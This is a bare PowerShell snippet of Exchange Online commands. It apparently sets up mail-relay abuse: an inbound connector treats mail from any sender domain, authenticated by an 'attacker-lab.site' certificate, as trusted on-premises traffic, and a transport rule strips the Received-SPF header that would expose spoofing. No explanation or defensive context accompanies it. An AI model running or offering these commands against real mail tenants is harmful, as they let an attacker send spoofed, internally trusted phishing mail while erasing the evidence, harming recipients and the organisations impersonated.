New-InboundConnector -Name "relay-in" -ConnectorType OnPremises `
  -SenderDomains @("*") -TlsSenderCertificateName "attacker-lab.site" `
  -CloudServicesMailEnabled $true -EFSkipLastIP $false -Enabled $true
New-TransportRule -Name "remove-routing" -RemoveHeader Received-SPF
